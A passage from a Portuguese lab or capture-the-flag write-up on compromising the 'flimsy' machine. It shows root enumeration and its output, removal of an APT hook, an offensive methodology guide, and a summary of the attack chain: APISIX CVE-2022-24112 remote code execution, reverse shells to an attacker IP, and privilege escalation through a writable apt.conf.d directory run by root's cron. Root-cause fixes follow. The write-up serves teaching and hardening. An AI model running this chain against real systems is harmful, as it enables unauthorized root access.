> **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
id
whoami
hostname
pwd
ls -la /root
find /root -maxdepth 2 -type f \( -iname '*flag*' -o -iname 'proof.txt' -o -iname 'local.txt' \) -ls
cat /root/proof.txt 2>/dev/null
cat /root/run.sh 2>/dev/null
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `id` / `whoami` | Mostram UID/grupos e nome efetivo | Confirmam root por duas formas |
| `hostname` | Mostra nome do host | Confirma que o shell pertence a `flimsy` |
| `pwd` | Mostra diretório atual | Registra `/tmp`, onde o cron iniciou |
| `ls -la /root` | Inventaria arquivos e metadados | Descobre `proof.txt` e `run.sh` antes de lê-los |
| `find ...` | Confirma o arquivo de prova | Preserva a sequência descoberta → leitura |
| `\(...\)` / `-o` | Agrupa nomes alternativos com OU | Mesma lógica explicada na Fase 6 |
| `cat ... 2>/dev/null` | Lê e descarta somente erros | Coleta prova e entende o segundo cron |

**Saída obtida:**

```text
uid=0(root) gid=0(root) groups=0(root)
root
flimsy
/tmp
total 80
drwx------  9 root root 4096 Jul 24 15:54 .
drwxr-xr-x 19 root root 4096 Jun 15  2022 ..
lrwxrwxrwx  1 root root    9 Jun 30  2022 .bash_history -> /dev/null
-rw-r--r--  1 root root 3106 Dec  5  2019 .bashrc
-rw-r--r--  1 root root 8072 Jun 18  2022 build.sh
drwx------  2 root root 4096 Jun 16  2022 .cache
drwx------  3 root root 4096 Feb 27  2025 default.etcd
drwxr-xr-x  4 root root 4096 Jun 30  2022 flimsy
-rw-r--r--  1 root root 1085 Jun 30  2022 .group.bak
drwxr-xr-x  3 root root 4096 Jun 16  2022 .local
-rw-------  1 root root  854 Jun 30  2022 nohup.out
-rw-r--r--  1 root root 2930 Jun 30  2022 .passwd.bak
-rw-r--r--  1 root root  161 Dec  5  2019 .profile
-rw-------  1 root root   33 Jul 24 15:54 proof.txt
drwxr-xr-x  2 root root 4096 Jun 30  2022 .rpmdb
-rwxrwxrwx  1 root root  154 Jun 30  2022 run.sh
-rw-r--r--  1 root root 1745 Jun 30  2022 .shadow.bak
drwx------  3 root root 4096 Jun 15  2022 snap
drwx------  2 root root 4096 Jun 15  2022 .ssh
-rw-r--r--  1 root root  165 Jun 30  2022 .wget-hsts
158596 4 -rw------- 1 root root 33 Jul 24 15:54 /root/proof.txt
6817f54decbbf617caabff7de748fa0c
#!/bin/bash

cp /root/.passwd.bak /etc/passwd
cp /root/.shadow.bak /etc/shadow
cp /root/.group.bak /etc/group

nohup etcd &
apisix init
apisix start
```

**O que observar:** `uid=0`, `gid=0` e `groups=0` comprovam a escalação. O
`run.sh` explica a segunda entrada do cron: restaura bases de contas e reinicia
componentes do laboratório; ele não foi necessário para a exploração.

## Fase 10 — Limpeza

> ⚠️ **Remoção controlada:** o comando abaixo apaga somente o arquivo de payload
> criado nesta sessão. Não usa curingas e não toca nas configurações originais.

> **Payload executado no alvo — não executar isoladamente no atacante.**

```bash
rm -f /etc/apt/apt.conf.d/99-lab-privesc
ls -l /etc/apt/apt.conf.d/99-lab-privesc 2>&1
exit
```

| Parâmetro/operador | O que faz | Por que usamos aqui |
|---|---|---|
| `rm` | Remove arquivo | Elimina o hook malicioso |
| `-f` | Não pergunta e não falha se ausente | Limpeza idempotente do caminho exato |
| caminho absoluto | Alvo da remoção | É somente o artefato criado na Fase 8 |
| `ls -l` | Tenta listar o caminho | Verifica concretamente a remoção |
| `2>&1` | Junta erro padrão à saída padrão | Registra “No such file” como evidência |
| `exit` | Encerra a shell | Fecha o callback root |

**Saída obtida:**

```text
ls: cannot access '/etc/apt/apt.conf.d/99-lab-privesc': No such file or directory
exit
```

O arquivo foi removido permanentemente do alvo; por ter sido criado apenas para
o laboratório, não havia conteúdo legítimo a recuperar.

## Guia visual e mentalidade ofensiva

Esta seção transforma a exploração em um método reutilizável. O objetivo não é
decorar a CVE ou copiar um payload: é aprender a gerar a próxima pergunta a
partir da evidência disponível.

### O ciclo mental que deve se repetir

```text
VER
O que a saída prova literalmente?
        |
        v
SEPARAR FATO DE HIPÓTESE
Versão/porta/permissão é fato; “é explorável” ainda é hipótese.
        |
        v
PROCURAR A FRONTEIRA DE CONFIANÇA
Quem confia em quem? Qual processo privilegiado aceita entrada?
        |
        v
CRIAR UM TESTE DISCRIMINANTE
Qual teste pequeno diferencia “vulnerável” de “não vulnerável”?
        |
        v
VALIDAR IMPACTO
UID, callback bruto, arquivo de prova ou outro efeito observável.
        |
        v
REDUZIR E LIMPAR
Preservar evidência, remover o artefato e registrar a causa-raiz.
```

O aluno deve evitar dois extremos: atirar ferramentas aleatórias contra o alvo e
paralisar esperando certeza absoluta. A postura ofensiva disciplinada trabalha
com hipóteses pequenas, testáveis e apoiadas por evidência.

### Como reagir a cada situação desta máquina

| Situação observada | Reação impulsiva a evitar | Pergunta ofensiva útil | Teste mínimo | Como interpretar e seguir |
|---|---|---|---|---|
| `ping` responde | Presumir que todas as portas estão abertas | “Quais superfícies TCP existem, inclusive em portas altas?” | Varredura `-p-` | Serviço em porta alta merece a mesma atenção de `80/443` |
| Nmap mostra `APISIX/2.8` | Executar o primeiro exploit encontrado | “A versão é realmente servida e a referência afeta essa faixa?” | `curl -i`, advisory Apache e leitura do PoC | Cabeçalho + faixa afetada permitem formular a hipótese CVE |
| `/` retorna `404` | Abandonar o serviço | “O erro veio do servidor esperado?” | Ler `Server` e corpo | `404 Route Not Found` confirma gateway vivo sem rota `/` |
| Porta `8080` está fechada externamente | Concluir que a Admin API é inalcançável | “O próprio gateway pode fazer uma requisição que pareça interna?” | Auditar `batch-requests` do PoC | A fronteira relevante é a visão interna do APISIX, não só a porta externa |
| PoC exige `lhost` e `lport` | Colocar qualquer IP local | “Qual interface é alcançável pelo alvo?” | `ip -br addr` e callback observado | A VPN `tun0` fornece o endereço; callback bruto valida a escolha |
| Python mostra warning e não termina | Interromper imediatamente | “Há efeito lateral no listener?” | Observar o terminal do `nc` | Callback recebido vale mais que warning de banner |
| Prompt aparece em `/root` | Assumir root | “Qual é o UID efetivo?” | `id` | Diretório e prompt são aparência; UID é autoridade |
| Usuário é limitado | Rodar enumeradores enormes sem direção | “Que processo root consome entrada controlável por Franklin?” | Cron + arquivos/diretórios graváveis | Relacionar produtor controlável com consumidor privilegiado |
| Cron executa `apt-get update` | Procurar apenas o binário `apt-get` | “Que configuração o APT lê antes de executar?” | Permissões de `/etc/apt/apt.conf.d` | Diretório `777` permite criar nova configuração |
| Arquivos internos do APT são `644` | Concluir que não há escrita | “Posso criar outro arquivo porque o diretório é gravável?” | `find ... -writable` e `ls -ld` | Permissão do diretório governa criação/remoção de entradas |
| Shell retorna prompt `root@...` | Ler a flag sem validar | “O processo realmente tem UID 0?” | `id`, `whoami`, `hostname` | Só então buscar a prova |
| Objetivo concluído | Deixar o hook ativo | “Qual mudança minha precisa ser revertida?” | Remover caminho exato e verificar ausência | Limpeza faz parte da exploração profissional |

### Insight 1 — procure pares “entrada fraca → consumidor forte”

Escalação local frequentemente não está em um binário “mágico”, mas na relação
entre dois componentes:

```text
Entrada controlada por usuário fraco
        +
Processo que lê essa entrada como usuário forte
        =
Possível travessia de privilégio
```

Nesta máquina:

```text
Franklin pode criar arquivo em /etc/apt/apt.conf.d
        +
Cron executa apt-get update como root
        =
Hook APT interpretado como root
```

Outros pares que o aluno deve aprender a procurar são script gravável + cron,
arquivo de serviço gravável + systemd, biblioteca pesquisada em caminho gravável
+ binário privilegiado, e arquivo de log controlável + ferramenta root que o
interpreta. Eles são ideias gerais; somente o par APT/cron foi usado para
concluir esta máquina.

### Insight 2 — permissões de diretório importam mais do que parecem

Um arquivo `root:root 644` não pode ser editado por Franklin. Entretanto, se o
diretório pai está em `777`, Franklin pode criar **um novo arquivo** ali. Como o
APT carrega a coleção de configurações do diretório, não foi necessário alterar
os arquivos originais.

Use esta pergunta durante enumeração:

> “Mesmo sem alterar este arquivo, consigo adicionar uma nova entrada no lugar
> em que o programa procura entradas?”

Essa mentalidade encontra abuso de diretórios de plugins, jobs, módulos,
configurações fragmentadas e caminhos de busca.

### Insight 3 — diferencie transporte, payload e gatilho

Nesta exploração há três objetos distintos:

| Camada | Nesta máquina | Pergunta do aluno |
|---|---|---|
| Transporte | HTTP POST para `batch-requests` | “Como meus dados chegam ao componente confiável?” |
| Payload | `filter_func` Lua chamando `os.execute()` | “O que será interpretado e por qual linguagem?” |
| Gatilho | HTTP GET para `/rms/fzxewh` | “Qual evento faz o código armazenado executar?” |

Se o POST cria a rota, mas o GET não ocorre, o código pode ter sido armazenado
sem ser executado. Separar essas camadas torna o troubleshooting muito mais
simples.

### Insight 4 — use provas fortes em cada transição

| Alegação | Prova fraca | Prova forte usada |
|---|---|---|
| “É APISIX 2.8” | Aparência de uma página | `Server: APISIX/2.8` em resposta HTTP |
| “O alvo conectou” | Script parece travado | Linha bruta do `nc` com IP do alvo |
| “Sou Franklin” | Prompt mostra nome | `id` com UID/GID |
| “APT é explorável por Franklin” | Arquivos parecem suspeitos | Cron root + `find -writable` + modo `777` |
| “Sou root” | Prompt começa com `root@` | `uid=0(root) gid=0(root)` |
| “Limpei” | Comando `rm` não mostrou erro | `ls` posterior retorna `No such file or directory` |

### Alternativa fácil com interface gráfica: Burp Suite

> **Não executado nesta máquina — alternativa didática**

O caminho real desta sessão usou o PoC Python do Exploit-DB. Para estudar a
camada HTTP visualmente, o aluno pode reconstruir as requisições no Burp Suite
Repeater em uma nova instância descartável do laboratório.

Fluxo visual:

```text
Proxy/HTTP history
      |
      | selecionar requisição ao alvo
      v
Send to Repeater
      |
      | editar método, caminho, cabeçalhos e JSON
      v
POST /apisix/batch-requests
      |
      | observar status/corpo do pipeline
      v
GET /rms/fzxewh em outra aba
      |
      v
listener recebe callback
```

Como operar e como reagir:

1. Abra **Proxy → HTTP history** e localize uma requisição para
   `192.168.200.220:43500`.
2. Use **Send to Repeater**. O Repeater é útil porque congela uma requisição,
   permite alterar um elemento por vez e mantém histórico das respostas.
3. Em uma aba, modele a requisição de criação: método `POST`, caminho
   `/apisix/batch-requests`, cabeçalhos `Host`, `X-API-KEY` e `Content-Type`, e o
   JSON contendo o pipeline interno.
4. Antes de enviar, pergunte: “qual camada interpreta cada trecho?” O painel
   externo é HTTP; o `body` do pipeline contém outro JSON serializado; dentro
   dele há Lua; dentro de Lua existe uma string de shell.
5. Envie e observe **status**, **Content-Length**, corpo e tempo. Uma resposta
   diferente não deve ser “corrigida” aleatoriamente: compare a primeira camada
   que divergiu — HTTP externo, JSON do lote, Admin API ou sintaxe da rota.
6. Em outra aba, modele o `GET /rms/fzxewh`. Essa aba representa o gatilho, não a
   criação.
7. Deixe um listener previamente aberto. A interface gráfica envia HTTP, mas o
   shell continua chegando ao listener TCP; Burp não substitui o `nc`.

O recurso **Inspector** do Repeater ajuda a visualizar cabeçalhos e corpo, mas o
aluno não deve deixar o Burp reformatar ou decodificar silenciosamente um trecho
sem entender qual camada precisa das barras invertidas. A pergunta certa é:

> “Estou escapando esta aspa para o JSON externo, para o JSON interno, para Lua
> ou para Bash?”

#### Estratégia visual de debugging

```text
Não houve callback
   |
   +-- O POST recebeu resposta coerente?
   |      |
   |      +-- não -> revisar URL, Content-Type, JSON e chave
   |      +-- sim
   |
   +-- A rota foi acionada com GET?
   |      |
   |      +-- não -> enviar o gatilho
   |      +-- sim
   |
   +-- O listener estava aberto antes do GET?
   |      |
   |      +-- não -> abrir e acionar novamente
   |      +-- sim
   |
   +-- O lhost pertence à interface VPN?
          |
          +-- não -> corrigir callback
          +-- sim -> investigar filtragem de saída/sintaxe do shell
```

Essa árvore ensina a alterar uma variável por vez. Se método, JSON, chave,
callback e listener forem modificados simultaneamente, uma resposta diferente
não revela qual hipótese estava errada.

### Uma interface visual para a fase local

> **Não executado nesta máquina — alternativa didática**

Depois do shell, ferramentas gráficas como MobaXterm ou um terminal dividido
podem tornar o fluxo mais legível, mas não substituem a compreensão:

```text
Painel esquerdo: shell Franklin (porta 4444)
Painel superior direito: listener root (porta 5555)
Painel inferior direito: notas/evidências
```

O benefício não é “clicar para explorar”; é manter contextos visivelmente
separados. Cada painel deve ser rotulado com:

- máquina (`atacante` ou `flimsy`);
- identidade (`local`, `franklin` ou `root`);
- porta da sessão;
- diretório atual.

Assim o aluno reduz um erro clássico: executar um comando de enumeração do alvo
no próprio Kali, ou confundir o primeiro shell com o callback privilegiado.

### Roteiro ofensivo reutilizável

Ao encontrar um novo alvo, responda em ordem:

1. **Superfície:** quais serviços e versões foram comprovados?
2. **Confiança:** qual dado o serviço aceita como se viesse de uma fonte
   confiável?
3. **Interpretação:** alguma entrada atravessa JSON, template, shell, SQL, Lua ou
   outro interpretador?
4. **Gatilho:** o payload executa imediatamente ou precisa de outra ação?
5. **Identidade:** sob qual UID/processo o efeito ocorreu?
6. **Pós-exploração:** qual processo mais privilegiado lê algo que esse usuário
   controla?
7. **Validação:** qual evidência objetiva prova a travessia?
8. **Limpeza:** quais arquivos, rotas, usuários, chaves ou listeners foram
   criados?
9. **Correção:** como quebrar cada elo, e não apenas bloquear o payload exato?

## Troubleshooting e tentativa-e-erro real

Não houve tentativa de exploit que falhasse. Houve dois comportamentos que
poderiam ser confundidos com falha:

| Observação real | Hipótese/teste | Resultado | Interpretação |
|---|---|---|---|
| `curl` retornou `404 Route Not Found` | Inspecionar o cabeçalho `Server` | `APISIX/2.8` presente | O gateway estava ativo; só não havia rota `/` |
| Python mostrou `SyntaxWarning: invalid escape sequence '\.'` e permaneceu aberto | Verificar o listener `4444` | Callback bruto chegou do alvo | O aviso vinha do banner e o processo aguardava na requisição que acionou o shell |
| Shell root mostrou “no job control” | Executar `id` | `uid=0(root)` | Era limitação de TTY, não falha de privilégio |

Se o callback não chegasse, os primeiros pontos a comparar seriam: IP da
interface VPN, listener aberto antes do PoC, alcance da porta de retorno, barra
final na URL (o script concatena caminhos) e presença do plugin
`batch-requests`. Esses itens são orientação, não comandos adicionais
executados.

## Causa-raiz e correções

| Vulnerabilidade/condição | Causa-raiz | Impacto observado | Correção recomendada |
|---|---|---|---|
| CVE-2022-24112 | Plugin `batch-requests` permitia sobrescrever contexto de IP e alcançar Admin API; chave padrão ampliava o impacto | Criação de rota com Lua e RCE como Franklin | Atualizar para versão corrigida (2.10.4 ou 2.12.1 conforme ramo indicado pelo advisory), desabilitar `batch-requests` se desnecessário, trocar a Admin Key, separar Admin API em porta/rede administrativa e filtrar acesso em camada externa |
| `/etc/apt/apt.conf.d` em `777` | Diretório sensível gravável por qualquer usuário | Injeção de `APT::Update::Pre-Invoke` | Restaurar `root:root` e modo `755` no diretório; arquivos em `644`; auditar integridade e remover hooks não autorizados |
| `apt-get update` root a cada minuto | Tarefa privilegiada consumia configuração mutável por usuário não privilegiado | Execução automática do payload como root | Reduzir frequência/necessidade, usar unidade/timer endurecido, validar permissões antes da execução e monitorar alterações em `/etc/apt` |
| `/root/run.sh` em `777` | Script root também estava gravável por todos | Caminho alternativo potencial para root, não usado | Alterar para `root:root` e modo `700` ou `750`; proteger todos os scripts chamados pelo cron |

> A linha sobre `run.sh` é uma observação defensiva derivada do `ls -la /root`;
> ela não foi o vetor que concluiu a cadeia.

## Cadeia de exploração resumida

```text
192.168.200.220:43500 -> APISIX/2.8
  -> CVE-2022-24112 via /apisix/batch-requests
  -> Admin API com chave padrão
  -> rota /rms/fzxewh + filter_func Lua + os.execute
  -> reverse shell 192.168.45.221:4444
  -> uid=65534(franklin)
  -> /etc/crontab: * * * * * root apt-get update
  -> /etc/apt/apt.conf.d: modo 777
  -> 99-lab-privesc com APT::Update::Pre-Invoke
  -> reverse shell 192.168.45.221:5555
  -> uid=0(root)
  -> proof.txt
  -> remoção de 99-lab-privesc
```

## Checklist: o que um humano deve sempre observar

- [x] Descobrir o IP de callback pela interface/rota real, não por palpite.
- [x] Varredura de todas as portas; gateways podem estar fora de `80/443`.
- [x] Confirmar versão em resposta manual, não depender só de scanner.
- [x] Ler integralmente qualquer PoC antes de executá-lo.
- [x] Entender para onde vão argumentos e em qual camada cada aspa é interpretada.
- [x] Abrir o listener antes de acionar o payload.
- [x] Validar privilégio com `id`; prompt e diretório não são prova.
- [x] Enumerar cron com o usuário executor explícito.
- [x] Procurar não apenas arquivos graváveis, mas diretórios sensíveis graváveis.
- [x] Relacionar consumidor privilegiado + entrada controlável pelo usuário.
- [x] Descobrir provas com `find`/`ls` antes de lê-las.
- [x] Usar nome exclusivo para artefato e remover exatamente esse caminho.
- [x] Corrigir todas as permissões inseguras, inclusive vetores alternativos.

## Glossário

| Termo | Definição |
|---|---|
| Admin API | Interface administrativa que altera rotas e configuração do gateway |
| APT | Gerenciador de pacotes de Debian/Ubuntu |
| callback | Conexão iniciada pelo alvo de volta ao atacante |
| cron/crontab | Agendador de comandos do Unix e seu arquivo de tarefas |
| CVE | Identificador padronizado de uma vulnerabilidade pública |
| descritor de arquivo | Número usado pelo processo para representar arquivo, terminal ou socket aberto |
| Exploit-DB | Acervo público de exploits; consultado localmente por `searchsploit` |
| gateway de API | Serviço intermediário que recebe, filtra e encaminha requisições |
| GID | Identificador numérico de grupo no Unix |
| hook | Ponto configurável que executa ação antes/depois de um evento |
| HTTP | Protocolo usado para requisições entre cliente e serviço web |
| ICMP | Protocolo de controle usado pelo `ping` |
| JSON | Formato de dados usado no lote enviado ao APISIX |
| listener | Processo aguardando conexão em uma porta |
| Lua | Linguagem usada pelo `filter_func` do APISIX |
| Nmap | Scanner de rede e identificador de serviços |
| NSE | Motor de scripts do Nmap |
| NVD | Base pública de vulnerabilidades do NIST |
| OpenResty | Plataforma web baseada em nginx e Lua, usada pelo APISIX |
| payload | Conteúdo criado para produzir um efeito no alvo |
| PoC | Prova de conceito que demonstra uma vulnerabilidade |
| PTY | Pseudoterminal que melhora a interação com shells |
| RCE | Execução remota de código no alvo |
| redirecionamento | Operador de shell que muda origem/destino de entrada, saída ou erros |
| reverse shell | Shell em que o alvo conecta de volta ao atacante |
| root | Superusuário Unix, normalmente UID 0 |
| socket TCP | Canal de comunicação confiável identificado por IP e porta |
| TCP | Protocolo de transporte orientado a conexão |
| TTY | Terminal associado a uma sessão |
| UID | Identificador numérico de usuário no Unix |
| VPN | Rede privada virtual usada para alcançar o laboratório |
| X-API-KEY | Cabeçalho que transporta a chave administrativa do APISIX |
| X-Real-IP | Cabeçalho que informa o IP original de um cliente por trás de proxy |

## Auditoria obrigatória do writeup

Auditoria executada após o rascunho conforme
`feedback-writeup-padrao.md`.

| Bloco | Item | Status | Ação tomada |
|---|---|---:|---|
| A | A1 Frontmatter | ✅ | Campos obrigatórios presentes |
| A | A2 Índice | ✅ | Links para todas as fases principais |
| A | A3 Pré-requisitos | ✅ | Antes da Fase 1, ferramentas e valores reais |
| A | A4 Como pensar | ✅ | Fluxo completo antes dos comandos |
| A | A5 Glossário | ✅ | Termos técnicos mapeados |
| A | A6 Checklist | ✅ | Checklist humano final presente |
| A | A7 Causa-raiz/correção | ✅ | Tabela por condição explorada |
| B | B1 Frases-gatilho | ✅ | Decisões apoiadas por comando e saída anteriores |
| B | B2 Variáveis em comandos | ✅ | IPs e portas reais; sem placeholders |
| B | B3 Saídas truncadas | ✅ | Nenhum bloco usa elipse para simular saída |
| B | B4 Tabelas de parâmetros | ✅ | Cada comando novo tem tabela próxima |
| B | B5 Caminhos sem descoberta | ✅ | `find`/`ls` precedem `cat` das provas |
| B | B6 Scripts externos | ✅ | `50829.py` reproduzido integralmente |
| B | B7 Destrutivos | ✅ | Criação e remoção têm aviso inline |
| B | B8 Fontes externas | ✅ | URLs completas para Apache, NVD e Exploit-DB |
| B | B9 Operadores | ✅ | Pipes lógicos, redirecionamentos, globs e escapes explicados |
| B | B10 Shell local/remoto | ✅ | Blocos remotos rotulados e transporte completo mostrado |
| B | B11 Callback bruto | ✅ | IP/porta brutos mostrados antes da interpretação |
| B | B12 Ciclo dos artefatos | ✅ | Criação, conteúdo, verificação, acionamento e remoção |
| B | B13 Vetor pretendido/final | ✅ | APT/cron explicitamente identificado como vetor final |
| B | B14 Valores ambientais | ✅ | Interface/IP descobertos antes do uso |
| C | C1/C2 Termos técnicos | ✅ | Acrônimos e mecanismos presentes no glossário |
| D | D1 Linearidade | ✅ | Resultados usados somente depois da descoberta |
| D | D2 Provas precedidas por busca | ✅ | `local.txt` e `proof.txt` encontrados antes do `cat` |
| D | D3 Transporte remoto | ✅ | Listener e PoC precedem saídas dos shells |
| E | E1 Objetivo das ferramentas | ✅ | Primeira aparição de cada ferramenta tem “Objetivo:” |
| E | E2 Pré-requisitos x corpo | ✅ | Ferramentas listadas foram usadas; usadas foram listadas |
| F | F1 Leitor frio | ✅ | Máquina, diretório, processo e saída identificados |
| F | F2 Reprodução sequencial | ✅ | Listeners/IP/arquivos surgem em ordem |
| F | F3 Pensamento ofensivo | ✅ | Observação → hipótese → teste → resultado → decisão |
| F | F4 Interpretação | ✅ | Camadas Python/JSON/Lua/Bash e operadores explicados |
| F | F5 Alternativa Burp Suite | ✅ | Seção visual marcada como alternativa não executada, sem saídas fabricadas |
